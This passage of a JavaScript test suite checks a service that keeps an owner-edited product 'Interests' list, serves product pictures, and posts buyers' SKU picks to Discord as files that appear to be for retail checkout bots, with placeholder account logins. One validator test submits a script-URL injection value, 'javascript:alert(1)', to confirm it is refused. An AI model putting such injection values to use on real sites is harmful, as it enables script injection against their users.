    sqlRun(`UPDATE premium_lists SET created_at = created_at - ${25 * 3600 * 1000} WHERE id = '${id}'`);
    const late = await fetch(premiumLink); assert.equal(late.status, 410);
    assert.match(await late.text(), /This link has expired\. Ask again from FAFO: Settings → Premium buyers\./);
    assert.equal((await premiumPost(premiumLink, { action: "remove", key: hashOf(ginaKey) })).status, 410, "and changes nothing");
    assert.equal(await premiumOf(ginaKey), true);
    let n = dbRows(`SELECT COUNT(*) AS n FROM premium_lists WHERE key_hash = '${hashOf(bobKey)}' AND created_at > ${Date.now() - 86400000}`)[0].n;
    while (n < 10) { assert.equal((await slots("/premium/list", bobKey, { name: "Owner" })).status, 200); n++; }
    const before = webhookPosts.length;
    assert.equal((await slots("/premium/list", bobKey, { name: "Owner" })).status, 429, "the 11th today");
    assert.equal(webhookPosts.length, before, "nothing posted");
  });

  console.log("\nInterests (page 1.9.142, 2026-11-12)");
  // Bob's FAFO sends order alerts (above), so it's the owner's here, and the only one that changes the list; Gina is a buyer.
  // The seed (INTEREST_SEED) and the additions (INTEREST_ADDS) are filled in from the product lookup separately, so only
  // their SKUs and shape are checked here.
  const iGet = async (key, q = "") => { const r = await fetchOnce(BASE + "/interests" + q, { headers: key ? { authorization: "Bearer " + key } : {}, cache: "no-store" }); return { status: r.status, cc: r.headers.get("cache-control"), body: await r.json() }; };
  const iPut = async (key, body) => { const r = await fetchOnce(BASE + "/interests", { method: "PUT", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: JSON.stringify(body) }); return { status: r.status, cc: r.headers.get("cache-control"), body: await r.json() }; };
  const iPicUp = async (key, data) => { const r = await fetchOnce(BASE + "/interests/pic", { method: "POST", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: JSON.stringify({ data }) }); return { status: r.status, body: await r.json() }; };
  const iPicGet = async (ref) => { const r = await fetchOnce(BASE + "/interests/pic/" + ref, { cache: "no-store" }); return { status: r.status, h: (n) => r.headers.get(n), bytes: Buffer.from(await r.arrayBuffer()) }; };
  const iItem = (sku, name, extra = {}) => ({ sku, store: "target", name, about: "", set: "", pic: "", tcg: "", ...extra });
  const iShown = (it) => ({ sku: it.sku, store: it.store, name: it.name, about: it.about, set: it.set, ref: it.pic || (it.tcg ? "t" + it.tcg : "") });
  // A product from interest-seed.js as the list keeps it: one line, without control characters (interestItem's cleaning).
  const iNorm = (v) => v == null ? "" : String(v).replace(/[\u0000-\u0008\u000e-\u001f\u007f-\u009f]/g, "").replace(/\s+/g, " ").trim();
  const iSeedShown = (it) => iShown({ sku: iNorm(it.sku), store: it.store, name: iNorm(it.name), about: iNorm(it.about), set: iNorm(it.set), pic: "", tcg: iNorm(it.tcg) });
  const iAdded = () => dbRows("SELECT id FROM interest_adds ORDER BY id").map((x) => x.id);
  const iPng = "data:image/png;base64," + PIXEL.toString("base64");
  const iFile = (store, storeKey, names, kind = "profiles") => kind === "logins"
    ? { store, storeKey, kind, text: names.map((n) => `${n.split(" ")[0].toLowerCase()}.${storeKey}@example.com:Sample-Pw-1`).join("\r\n") }
    : { store, storeKey, kind, text: slotCsv(names.map((n) => slotRow(n, `${n.split(" ")[0].toLowerCase()}.${storeKey}@example.com`))), assigned: 0 };
  const iSubmit = async (files, extra = {}) => {
    const before = webhookPosts.length;
    const r = await fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + ginaKey, "content-type": "application/json" },
      body: JSON.stringify({ files, name: "Gina", slots: files.filter((f) => f.kind === "profiles").length, batch: "int" + rid(), ...extra }) });
    assert.equal(r.status, 200, await r.clone().text());
    const posts = webhookPosts.slice(before).filter((m) => m.content.startsWith("📦") || m.content.startsWith("-# More files"));
    return { d: await r.json(), posts, files: posts.flatMap((m) => m.files) };
  };
  let irev = 0, iUp;
  await test("interests: a license is needed; a buyer gets the seed with the additions' new products, the owner gets it with each item's pic and tcg", async () => {
    assert.equal((await iGet(null)).status, 401);
    assert.equal((await iGet("PVLT-NOPE-NOPE-NOPE-NOPE")).status, 401);
    const g = await iGet(ginaKey);
    assert.equal(g.status, 200); assert.equal(g.cc, "no-store");
    assert.equal(g.body.rev, SEED_REV, "the seed, until the owner saves a list: its rev counts the additions in it");
    assert.equal(g.body.owner, false);
    assert.equal(g.body.sent, null, "never sent its picks on their own (1.9.155)");
    assert.equal(SEED_KEYS.length, 30, "the 30 SKUs the owner gave");
    assert.deepEqual(g.body.items.map(iKey), SEED_ALL, "the seed's SKUs in order, then each addition's that the seed doesn't have, once each");
    assert.equal(g.body.items.length, INTEREST_SEED.length + SEED_NEW.length, "the seed plus the new SKUs");
    assert.deepEqual(g.body.items.slice(INTEREST_SEED.length), SEED_NEW.map(iSeedShown), "the added products as interest-seed.js has them");
    for (const it of g.body.items) {
      assert.deepEqual(Object.keys(it), ["sku", "store", "name", "about", "set", "ref"], "a buyer gets no pic or tcg");
      assert.ok(/^[A-Za-z0-9-]{3,24}$/.test(it.sku) && ["target", "pokemoncenter"].includes(it.store) && typeof it.name === "string" && it.name.trim() === it.name && it.name.length >= 1 && it.name.length <= 120, JSON.stringify(it));
      assert.ok(typeof it.about === "string" && it.about.length <= 400 && typeof it.set === "string" && it.set.length <= 60, JSON.stringify(it));
      assert.match(it.ref, /^(t\d{1,10})?$/, "a TCGplayer product's picture, or none");
    }
    assert.equal(new Set(g.body.items.map(iKey)).size, SEED_ALL.length, "each once");
    const o = await iGet(bobKey);
    assert.equal(o.status, 200); assert.equal(o.body.owner, true); assert.equal(o.body.rev, SEED_REV);
    assert.ok(!("sent" in o.body), "the owner's FAFO doesn't send picks");
    assert.deepEqual(o.body.items.map((it) => iShown(it)), g.body.items, "the same list");
    assert.ok(o.body.items.every((it) => it.pic === "" && /^(\d{1,10})?$/.test(it.tcg) && it.ref === (it.tcg ? "t" + it.tcg : "")), "with what the owner edits");
    assert.deepEqual((await iGet(ginaKey, "?rev=" + SEED_REV)).body, { rev: SEED_REV, owner: false, same: true, sent: null }, "nothing new; a buyer's answer says it never sent its picks on their own (1.9.155)");
    if (SEED_REV) assert.equal((await iGet(ginaKey, "?rev=0")).body.items.length, SEED_ALL.length, "a FAFO with 1.9.142's seed (rev 0) gets the list again");
    assert.equal((await iGet(ginaKey, "?rev=" + (SEED_REV + 3))).body.items.length, SEED_ALL.length, "another rev gets the list");
    assert.equal((await iGet(ginaKey, "?rev=")).body.items.length, SEED_ALL.length, "and so does none");
    assert.equal((await fetch(BASE + "/interests", { method: "OPTIONS" })).status, 204);
    assert.deepEqual(iAdded(), [], "not noted as applied while the list is the seed: the owner's first save notes them with its list");
  });
  await test("interests: only the owner's FAFO changes the list, and only from the rev it has", async () => {
    const list = [iItem("88897899", "Sample Elite Trainer Box")];
    assert.equal((await iPut(null, { rev: 0, items: list })).status, 401);
    const g = await iPut(ginaKey, { rev: 0, items: list });
    assert.equal(g.status, 403); assert.deepEqual(g.body, { error: "only your seller's FAFO can change this" });
    assert.equal(g.cc, "no-store");
    // 0 is 1.9.142's seed, before the additions: a FAFO that had it sees them first.
    for (const rev of [5, undefined, String(SEED_REV), -1, ...(SEED_REV ? [0] : [])]) {
      const r = await iPut(bobKey, { rev, items: list });
      assert.equal(r.status, 409, String(rev)); assert.deepEqual(r.body, { error: "changed", rev: SEED_REV });
    }
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM interest_list")[0].n, 0, "nothing written");
    assert.equal((await iGet(ginaKey)).body.rev, SEED_REV);
  });
  await test("interests: a list with a bad product is refused, saying which", async () => {
    const good = iItem("88897899", "Sample Elite Trainer Box");
    const bad = [
      [{ sku: "12" }, /SKU/], [{ sku: "888 97899" }, /SKU/], [{ sku: "x".repeat(25) }, /SKU/], [{ sku: null }, /SKU/],
      [{ store: "walmart" }, /store/], [{ store: "Target" }, /store/],
      [{ name: "" }, /name/], [{ name: " \n\t " }, /name/], [{ name: "x".repeat(121) }, /name/], [{ name: 7 }, /name/],
      [{ about: "x".repeat(401) }, /description/], [{ set: "x".repeat(61) }, /set/],
      [{ pic: "javascript:alert(1)" }, /picture/], [{ pic: "h" + "0".repeat(32) }, /picture wasn't uploaded/],
      [{ tcg: "12a" }, /TCGplayer/], [{ tcg: "12345678901" }, /TCGplayer/],
      [{ sku: "88897899", name: "The same SKU again" }, /already/],
    ];
    for (const [change, err] of bad) {
      const r = await iPut(bobKey, { rev: SEED_REV, items: [good, iItem("88897898", "Sample Booster Box", change)] });
      assert.equal(r.status, 400, JSON.stringify(change)); assert.match(r.body.error, err); assert.equal(r.body.at, 1, JSON.stringify(change));
    }
    assert.deepEqual((await iPut(bobKey, { rev: SEED_REV, items: [good, "nope"] })).body, { error: "that isn't a product", at: 1 });
    assert.equal((await iPut(bobKey, { rev: SEED_REV, items: "nope" })).status, 400);
    const many = await iPut(bobKey, { rev: SEED_REV, items: Array.from({ length: 301 }, (_, i) => iItem(String(10000000 + i), "Sample " + i)) });
    assert.equal(many.status, 400); assert.equal(many.body.at, 300);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM interest_list")[0].n, 0, "nothing written");
  });
  await test("interests: a good save bumps the rev; every FAFO gets it, cleaned, and ?rev= of it answers same", async () => {
    const list = [
      { ...iItem(" 88897899 ", "  Sample\n\tElite Trainer Box\u0007 ", { about: "Nine packs,\r\nsleeves and dice.", set: "Sample Set" }), extra: "dropped" },
      iItem("100-10001", "Sample Booster Bundle", { store: "pokemoncenter", set: "Sample Set", tcg: 712103 }),
      iItem("88897899", "The same SKU at the other store", { store: "pokemoncenter" }),
    ];
    assert.deepEqual(iAdded(), [], "nothing noted while the list is the seed");
    const r = await iPut(bobKey, { rev: SEED_REV, items: list });
    assert.equal(r.status, 200, JSON.stringify(r.body)); assert.equal(r.cc, "no-store");
    const saved = [
      iItem("88897899", "Sample Elite Trainer Box", { about: "Nine packs, sleeves and dice.", set: "Sample Set" }),
      iItem("100-10001", "Sample Booster Bundle", { store: "pokemoncenter", set: "Sample Set", tcg: "712103" }),
      iItem("88897899", "The same SKU at the other store", { store: "pokemoncenter" }),
    ];
    const rev = SEED_REV + 1;
    assert.deepEqual(r.body, { rev, owner: true, items: saved.map((it) => ({ ...iShown(it), pic: it.pic, tcg: it.tcg })) }, "answered as GET, for the owner");
    assert.deepEqual((await iGet(ginaKey)).body, { rev, owner: false, items: saved.map(iShown), sent: null }, "a buyer gets it, without the additions it doesn't keep");
    assert.deepEqual((await iGet(ginaKey, "?rev=" + rev)).body, { rev, owner: false, same: true, sent: null });
    assert.deepEqual((await iGet(bobKey, "?rev=" + rev)).body, { rev, owner: true, same: true });
    const stale = await iPut(bobKey, { rev: SEED_REV, items: list });
    assert.equal(stale.status, 409); assert.deepEqual(stale.body, { error: "changed", rev }, "made from the seed: another device saved since");
    assert.deepEqual(dbRows("SELECT rev FROM interest_list"), [{ rev }]);
    assert.deepEqual(iAdded(), ADD_IDS, "the save noted the additions as applied");
    irev = rev;
  });
  await test("interests: the owner uploads a picture; it's served once the list shows it, with its type and headers", async () => {
    assert.equal((await iPicUp(null, iPng)).status, 401);
    assert.equal((await iPicUp(ginaKey, iPng)).status, 403, "only the owner's FAFO");
    for (const data of ["data:image/gif;base64,R0lGODlhAQABAAAAACw=", "not a picture", "data:image/png;base64,", "data:image/png;base64," + Buffer.from("<p>hi</p>").toString("base64"), 7]) {
      assert.equal((await iPicUp(bobKey, data)).status, 400, String(data));
    }
    const big = Buffer.concat([PIXEL, Buffer.alloc(150 * 1024)]);
    assert.equal((await iPicUp(bobKey, "data:image/png;base64," + big.toString("base64"))).status, 413, "150 KB at most");
    const up = await iPicUp(bobKey, iPng);
    assert.equal(up.status, 200);
    assert.deepEqual(up.body, { ref: "h" + createHash("sha256").update(PIXEL).digest("hex").slice(0, 32) }, "named by its hash");
    assert.deepEqual((await iPicUp(bobKey, iPng)).body, up.body, "the same picture again is the same one");
    assert.deepEqual(dbRows(`SELECT type FROM interest_pics WHERE ref = '${up.body.ref}'`), [{ type: "image/png" }]);
    iUp = up.body.ref;
    const before = await iPicGet(iUp);
    assert.equal(before.status, 404, "not before the list shows it"); assert.equal(before.h("cache-control"), "no-store");
    const r = await iPut(bobKey, { rev: irev, items: [iItem("88897899", "Sample Elite Trainer Box", { pic: iUp, tcg: "712100" }), iItem("88897898", "Sample Booster Box", { tcg: "712101" })] });
    assert.equal(r.status, 200); irev = r.body.rev;
    assert.deepEqual(r.body.items.map((it) => [it.ref, it.pic, it.tcg]), [[iUp, iUp, "712100"], ["t712101", "", "712101"]], "an upload shows over its TCGplayer picture");
    const p = await iPicGet(iUp);
    assert.equal(p.status, 200);
    assert.equal(p.h("content-type"), "image/png");
    assert.equal(p.h("cache-control"), "public, max-age=31536000, immutable");
    assert.equal(p.h("access-control-allow-origin"), "*");
    assert.equal(p.h("cross-origin-resource-policy"), "cross-origin");
    assert.equal(p.h("x-content-type-options"), "nosniff");
    assert.deepEqual(p.bytes, PIXEL);
    for (const ref of ["h" + "f".repeat(32), "t999999", "x1", "h12", "t712100"]) {
      const n = await iPicGet(ref);
      assert.equal(n.status, 404, ref); assert.equal(n.h("cache-control"), "no-store", ref);
    }
  });
  await test("interests: a TCGplayer product's picture is fetched once from its image servers, kept, then served from here", async () => {
    imageHits.length = 0;
    const a = await iPicGet("t712101");
    assert.equal(a.status, 200);
    assert.equal(a.h("content-type"), "image/png");
    assert.equal(a.h("cache-control"), "public, max-age=604800");
    assert.equal(a.h("access-control-allow-origin"), "*"); assert.equal(a.h("cross-origin-resource-policy"), "cross-origin"); assert.equal(a.h("x-content-type-options"), "nosniff");
    assert.deepEqual(a.bytes, PIXEL);
    assert.deepEqual(imageHits, ["/img/fit/712101.jpg"]);
    assert.deepEqual(dbRows("SELECT type FROM interest_pics WHERE ref = 't712101'"), [{ type: "image/png" }], "kept");
    const b = await iPicGet("t712101");
    assert.equal(b.status, 200); assert.deepEqual(b.bytes, PIXEL);
    assert.deepEqual(imageHits, ["/img/fit/712101.jpg"], "the second time from here");
    // One whose picture doesn't come (the stand-in servers answer a page for 650002): 404, not kept, and asked again.
    const r = await iPut(bobKey, { rev: irev, items: [iItem("88897899", "Sample Elite Trainer Box", { pic: iUp, tcg: "712100" }), iItem("88897898", "Sample Booster Box", { tcg: "712101" }),
      iItem("88897904", "Sample Collection", { tcg: "650002" })] });
    assert.equal(r.status, 200); irev = r.body.rev;
    imageHits.length = 0;
    const c = await iPicGet("t650002");
    assert.equal(c.status, 404); assert.equal(c.h("cache-control"), "no-store");
    const tries = imageHits.length;
    assert.ok(tries > 0, "TCGplayer was asked");
    assert.equal((await iPicGet("t650002")).status, 404);
    assert.ok(imageHits.length > tries, "and asked again the next time");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM interest_pics WHERE ref = 't650002'")[0].n, 0);
    imageHits.length = 0;
    assert.equal((await iPicGet("t712102")).status, 404);
    assert.deepEqual(imageHits, [], "a product the list doesn't show isn't fetched");
  });
  await test("interests: a picture the list stops showing isn't served; saving drops TCGplayer's, and uploads a day old", async () => {
    const r = await iPut(bobKey, { rev: irev, items: [iItem("88897899", "Sample Elite Trainer Box", { tcg: "712100" })] });
    assert.equal(r.status, 200); irev = r.body.rev;
    assert.equal((await iPicGet(iUp)).status, 404, "the upload, off the list");
    assert.equal((await iPicGet("t712101")).status, 404, "a product off the list");
    assert.deepEqual(dbRows("SELECT ref FROM interest_pics ORDER BY ref").map((x) => x.ref), [iUp], "TCGplayer's no item shows went; the upload is kept a day");
    sqlRun(`UPDATE interest_pics SET at = at - ${2 * 86400000} WHERE ref = '${iUp}'`);
    const again = await iPut(bobKey, { rev: irev, items: r.body.items.map((it) => ({ ...it, ref: undefined })) });
    assert.equal(again.status, 200); irev = again.body.rev;
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM interest_pics")[0].n, 0, "an upload over a day old that nothing shows goes");
    assert.equal((await iPut(bobKey, { rev: irev, items: [iItem("88897899", "Sample", { pic: iUp })] })).status, 400, "and can't be used without uploading it again");
  });
  await test("interests: a batch carries the SKUs ticked for each of its stores, on the list, in its order, after that store's files: Shikari's one a line, then Valor's with commas", async () => {
    const r = await iPut(bobKey, { rev: irev, items: [iItem("88897899", "Sample Elite Trainer Box"), iItem("100-10001", "Sample PC Bundle", { store: "pokemoncenter" }),
      iItem("88897898", "Sample Booster Box"), iItem("100-10002", "Sample PC Tin", { store: "pokemoncenter" }), iItem("1011407490", "Sample Tin"), iItem("88897904", "Sample Collection")] });
    assert.equal(r.status, 200); irev = r.body.rev;
    const files = [iFile("Target", "target", ["Gina Int1", "Gina Int2"]), iFile("Target", "target", ["Gina Int1", "Gina Int2"], "logins"), iFile("Pokémon Center", "pokemoncenter", ["Gina Int3"])];
    const interests = { target: ["1011407490", "88897899", "88897899", "99999999", "100-10001"], pokemoncenter: ["100-10002"], walmart: ["12345678"] };
    const stores = [{ name: "Target", n: 2 }, { name: "Pokémon Center", n: 1 }];
    const s = await iSubmit(files, { interests, stores });
    assert.deepEqual(s.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt", "gina-target-shikari-skus.txt", "gina-target-valor-skus.txt",
      "gina-pokemon-center-aycd.json", "gina-pokemon-center-shikari.csv", "gina-pokemon-center-shikari-skus.txt", "gina-pokemon-center-valor-skus.txt"]);
    const sk = s.files.filter((f) => f.name.endsWith("-skus.txt"));
    assert.deepEqual(sk.map((f) => f.text), ["88897899\r\n1011407490", "88897899,1011407490", "100-10002", "100-10002"],
      "the list's order, once each, only that store's, only what's on the list: one a line, then on one line with a comma between (none at the end)");
    assert.ok(sk.every((f) => /^text\/plain/.test(f.type)));
    assert.ok(!s.files.some((f) => /-target-skus\.txt$/.test(f.name)), "the old name is gone");
    assert.deepEqual(s.d.skus, { target: 2, pokemoncenter: 1 });
    // The message is as it was without them (the owner chose a file only).
    const plainBatch = await iSubmit(files, { stores });
    assert.deepEqual(plainBatch.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt", "gina-pokemon-center-aycd.json", "gina-pokemon-center-shikari.csv"]);
    assert.equal(plainBatch.d.skus, undefined);
    assert.equal(s.posts.length, 1); assert.equal(plainBatch.posts.length, 1);
    assert.equal(s.posts[0].content.split("\n⏳")[0], plainBatch.posts[0].content.split("\n⏳")[0]);
  });
  await test("interests: no file for a store the batch doesn't have, none ticked, or interests that aren't right; the batch goes on", async () => {
    const files = [iFile("Target", "target", ["Gina Int4"])];
    const pcOnly = await iSubmit(files, { interests: { pokemoncenter: ["100-10001"] } });
    assert.deepEqual(pcOnly.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv"], "Pokémon Center isn't in this batch");
    assert.equal(pcOnly.d.skus, undefined);
    for (const interests of [{ target: [] }, { target: ["99999999"] }, "nope", [["target", ["88897899"]]], { target: "88897899" }, { target: [null, {}, ["88897899"], "8 8"] }, null]) {
      const s = await iSubmit(files, { interests });
      assert.deepEqual(s.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv"], JSON.stringify(interests));
      assert.equal(s.d.skus, undefined);
    }
  });
  await test("interests: with more than 10 files, each store's SKUs still follow its files into the next message, Valor's after Shikari's", async () => {
    const files = [
      iFile("Walmart", "walmart", ["Gina W1"]), iFile("Walmart", "walmart", ["Gina W1"], "logins"),
      iFile("Best Buy", "bestbuy", ["Gina B1"]), iFile("Kohl's", "kohls", ["Gina K1"]),
      iFile("Pokémon Center", "pokemoncenter", ["Gina P1"]),
      iFile("Target", "target", ["Gina T1"]), iFile("Target", "target", ["Gina T1"], "logins"),
    ];
    const s = await iSubmit(files, { interests: { target: ["88897898"], pokemoncenter: ["100-10001", "100-10002"] } });
    assert.equal(s.posts.length, 2, "two messages");
    assert.deepEqual(s.posts.map((m) => m.files.map((f) => f.name)), [
      ["gina-walmart-aycd.json", "gina-walmart-shikari.csv", "gina-walmart-logins.txt", "gina-best-buy-aycd.json", "gina-best-buy-shikari.csv", "gina-kohl-s-aycd.json",
        "gina-kohl-s-shikari.csv", "gina-pokemon-center-aycd.json", "gina-pokemon-center-shikari.csv", "gina-pokemon-center-shikari-skus.txt"],
      ["gina-pokemon-center-valor-skus.txt", "gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt", "gina-target-shikari-skus.txt", "gina-target-valor-skus.txt"]]);
    assert.match(s.posts[1].content, /^-# More files for the batch from \*\*@gina\*\* · license …\w{4} \(11–16 of 16\)\.$/);
    assert.deepEqual(s.files.filter((f) => f.name.endsWith("-skus.txt")).map((f) => f.text), ["100-10001\r\n100-10002", "100-10001,100-10002", "88897898", "88897898"]);
    assert.deepEqual(s.d.skus, { pokemoncenter: 2, target: 1 });
  });
  await test("interests: beside a store typed as Target (before 1.9.94), Target's SKUs follow Target's own files, by its key", async () => {
    // Both groups are named Target. The page sends a logins file with no store key: it's the group of the profiles before it.
    const typed = (names) => ({ ...iFile("Target", "target", names), storeKey: "other:target" });
    const logins = (names) => ({ ...iFile("Target", "target", names, "logins"), storeKey: undefined });
    const typedFirst = await iSubmit([typed(["Gina O1"]), iFile("Target", "target", ["Gina T2"]), logins(["Gina T2"])], { interests: { target: ["88897899"] } });
    assert.deepEqual(typedFirst.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv",
      "gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt", "gina-target-shikari-skus.txt", "gina-target-valor-skus.txt"], "the typed store's group first: still sent");
    assert.deepEqual(typedFirst.files.slice(-2).map((f) => f.text), ["88897899", "88897899"]);
    assert.deepEqual(typedFirst.d.skus, { target: 1 });
    const targetFirst = await iSubmit([iFile("Target", "target", ["Gina T3"]), logins(["Gina T3"]), typed(["Gina O2"])], { interests: { target: ["88897899"] } });
    assert.deepEqual(targetFirst.files.map((f) => f.name), ["gina-target-aycd.json", "gina-target-shikari.csv", "gina-target-logins.txt", "gina-target-shikari-skus.txt", "gina-target-valor-skus.txt",
      "gina-target-aycd.json", "gina-target-shikari.csv"], "right after Target's logins, not after the typed store's files");
  });

  console.log("\nInterests sent from the Interests page (page 1.9.155, 2026-11-17)");
  // The owner: "Include a submit button in Interests, that way buyers doesn't have to unsubmit and submit their profiles
  // again. Submit can directly send sku numbers to FAFO's discord." POST /interests/send posts a buyer's picks on their own:
  // one message, with the SKU files a batch has (<buyer>-<store>-shikari-skus.txt and -valor-skus.txt). Zoe is a buyer of her own here, so Gina's answers stay
  // `sent: null`; Bob's FAFO is the owner's. The list is the one saved above: Target 88897899, 88897898, 1011407490 and
  // 88897904, Pokémon Center 100-10001 and 100-10002, in that order.
  let zoeKey, zoeLast;   // Zoe's last post: {at, sig}
  const TGT = ["88897899", "88897898", "1011407490", "88897904"];
  const sendI = async (key, body) => {
    const r = await fetchOnce(BASE + "/interests/send", { method: "POST", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" },
      body: typeof body === "string" ? body : JSON.stringify(body) });
    return { status: r.status, cc: r.headers.get("cache-control"), body: await r.json() };
  };
  const sendPosts = (before) => webhookPosts.slice(before).filter((m) => m.content.startsWith("🎯"));
  // The sig as the page works it out: the first 16 hex of the SHA-256 of the kept picks as JSON, store keys sorted.
  const sigOf = (o) => createHash("sha256").update(JSON.stringify(Object.fromEntries(Object.keys(o).sort().map((k) => [k, o[k]])))).digest("hex").slice(0, 16);
  const sendRow = (key) => dbRows(`SELECT day, n, last_at, last_sig FROM interest_sends WHERE key_hash = '${hashOf(key)}'`)[0] || null;
  const utcDay = (ms) => new Date(ms).toISOString().slice(0, 10);
  const zoeTail = () => `\n-# license …${zoeKey.slice(-4)}`;
  await test("interests send: a license is needed, and the owner's FAFO doesn't send picks; nothing is posted or kept", async () => {
    sqlRun(`UPDATE requests SET created_at = created_at - 3600000 WHERE created_at > ${Date.now() - 3600000}`);   // room for a sign-in this hour
    zoeKey = await newKey("zoe");
    const before = webhookPosts.length;
    for (const key of [null, "PVLT-NOPE-NOPE-NOPE-NOPE", "not a key"]) {
      const r = await sendI(key, { interests: { target: ["88897899"] } });
      assert.deepEqual([r.status, r.body, r.cc], [401, { error: "license not recognized" }, "no-store"], String(key));
    }
    const o = await sendI(bobKey, { interests: { target: ["88897899"] }, name: "Bob" });
    assert.deepEqual([o.status, o.body, o.cc], [403, { error: "your FAFO keeps the list: buyers send their picks" }, "no-store"]);
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM interest_sends")[0].n, 0, "nothing kept, nor for the batches' SKUs above");
    assert.deepEqual(dbRows("SELECT name FROM pragma_table_info('interest_sends') ORDER BY cid").map((x) => x.name), ["key_hash", "day", "n", "last_at", "last_sig"]);
    assert.equal((await fetchOnce(BASE + "/interests/send", { headers: { authorization: "Bearer " + zoeKey } })).status, 404, "POST only");
    assert.equal((await fetchOnce(BASE + "/interests/send", { method: "OPTIONS" })).status, 204);
  });
  await test("interests send: the SKUs ticked that the list has go per store, in the list's order, as <buyer>-<store>-shikari-skus.txt and -valor-skus.txt files in one message", async () => {
    const before = webhookPosts.length, t0 = Date.now();
    // Out of the list's order, one twice, a number, one the list doesn't have, one of the other store's, malformed ones, and a
    // store the list doesn't have first.
    const r = await sendI(zoeKey, { name: "  Zoë \n  Sample ", interests: { walmart: ["12345678"], pokemoncenter: ["100-10002", "88897899", "100-10001", null, "1 0"],
      target: ["88897904", "1011407490", "88897899", 88897898, "88897899", "99999999", "100-10001", {}] } });
    assert.equal(r.status, 200, JSON.stringify(r.body)); assert.equal(r.cc, "no-store");
    const kept = { target: TGT, pokemoncenter: ["100-10001", "100-10002"] };
    assert.deepEqual(r.body, { ok: true, at: r.body.at, counts: { target: 4, pokemoncenter: 2 }, sig: sigOf(kept) });
    assert.ok(r.body.at >= t0 && r.body.at <= Date.now(), "when it went");
    assert.equal(r.body.sig, createHash("sha256").update('{"pokemoncenter":["100-10001","100-10002"],"target":["88897899","88897898","1011407490","88897904"]}').digest("hex").slice(0, 16),
      "the form the page works out: store keys sorted, SKUs in the list's order, no spaces");
    const posts = sendPosts(before);
    assert.equal(webhookPosts.length, before + 1); assert.equal(posts.length, 1, "one message");
    const m = posts[0];
    assert.equal(m.content, `🎯 **@zoe** sent their Interests: Target 4 · Pokémon Center 2${zoeTail()}`);
    assert.deepEqual(m.files.map((f) => [f.name, f.text]), [["zoe-target-shikari-skus.txt", "88897899\r\n88897898\r\n1011407490\r\n88897904"],
      ["zoe-target-valor-skus.txt", "88897899,88897898,1011407490,88897904"],
      ["zoe-pokemon-center-shikari-skus.txt", "100-10001\r\n100-10002"], ["zoe-pokemon-center-valor-skus.txt", "100-10001,100-10002"]]);
    assert.ok(m.files.every((f) => /^text\/plain/.test(f.type)));
    assert.deepEqual(m.allowed_mentions, { parse: [] });
    const row = sendRow(zoeKey);
    assert.deepEqual(row, { day: row.day, n: 1, last_at: r.body.at, last_sig: r.body.sig });
    assert.ok([utcDay(t0), utcDay(Date.now())].includes(row.day), row.day);
    assert.ok(!JSON.stringify(dbRows("SELECT * FROM interest_sends")).includes("88897899"), "the picks themselves aren't kept");
    zoeLast = { at: r.body.at, sig: r.body.sig };
  });
  await test("interests send: GET /interests tells each of the buyer's FAFOs what was sent last, with the list or without it", async () => {
    const g = await iGet(zoeKey);
    assert.equal(g.status, 200); assert.equal(g.body.rev, irev);
    assert.deepEqual(g.body.sent, zoeLast);
    assert.deepEqual((await iGet(zoeKey, "?rev=" + irev)).body, { rev: irev, owner: false, same: true, sent: zoeLast });
    assert.deepEqual((await iGet(ginaKey, "?rev=" + irev)).body, { rev: irev, owner: false, same: true, sent: null }, "a buyer who never sent");
    assert.deepEqual((await iGet(bobKey, "?rev=" + irev)).body, { rev: irev, owner: true, same: true }, "the owner's FAFO doesn't send");
  });
  await test("interests send: the same picks again post nothing and aren't counted, ticked another way too; others post", async () => {
    const before = webhookPosts.length;
    for (const interests of [
      { target: ["88897904", "1011407490", "88897898", "88897899"], pokemoncenter: ["100-10002", "100-10001"] },
      { pokemoncenter: ["100-10001", "100-10002", "99999999"], target: [...TGT, "100-10002"], walmart: ["12345678"] },
    ]) {
      const r = await sendI(zoeKey, { interests, name: "Another name" });
      assert.deepEqual([r.status, r.body, r.cc], [200, { ok: true, same: true, at: zoeLast.at, sig: zoeLast.sig }, "no-store"], JSON.stringify(interests));
    }
    assert.equal(webhookPosts.length, before, "nothing posted");
    assert.equal(sendRow(zoeKey).n, 1, "not counted");
    const r = await sendI(zoeKey, { name: "Zoë Sample", interests: { target: ["1011407490", "88897899"], pokemoncenter: [] } });
    assert.equal(r.status, 200, JSON.stringify(r.body));
    assert.deepEqual([r.body.counts, r.body.sig], [{ target: 2 }, sigOf({ target: ["88897899", "1011407490"] })]);
    const m = sendPosts(before);
    assert.equal(m.length, 1);
    assert.equal(m[0].content, `🎯 **@zoe** sent their Interests: Target 2${zoeTail()}`, "only the stores with picks");
    assert.deepEqual(m[0].files.map((f) => [f.name, f.text]), [["zoe-target-shikari-skus.txt", "88897899\r\n1011407490"], ["zoe-target-valor-skus.txt", "88897899,1011407490"]]);
    assert.equal(sendRow(zoeKey).n, 2);
    zoeLast = { at: r.body.at, sig: r.body.sig };
    assert.deepEqual((await iGet(zoeKey)).body.sent, zoeLast);
  });
  await test("interests send: named after the Discord name whatever is typed (2026-12-12), as a batch is; a key made by hand by the name typed, else the license", async () => {
    // With the same picks, this file and a batch's SKU file are the same but for whose they are; a batch's SKUs don't count
    // as a send.
    const before = webhookPosts.length;
    const r = await sendI(zoeKey, { name: "Gina", interests: { target: ["1011407490", "88897898"] } });
    assert.equal(r.status, 200, JSON.stringify(r.body));
    const mine = sendPosts(before)[0];
    assert.equal(mine.content, `🎯 **@zoe** sent their Interests: Target 2${zoeTail()}`);
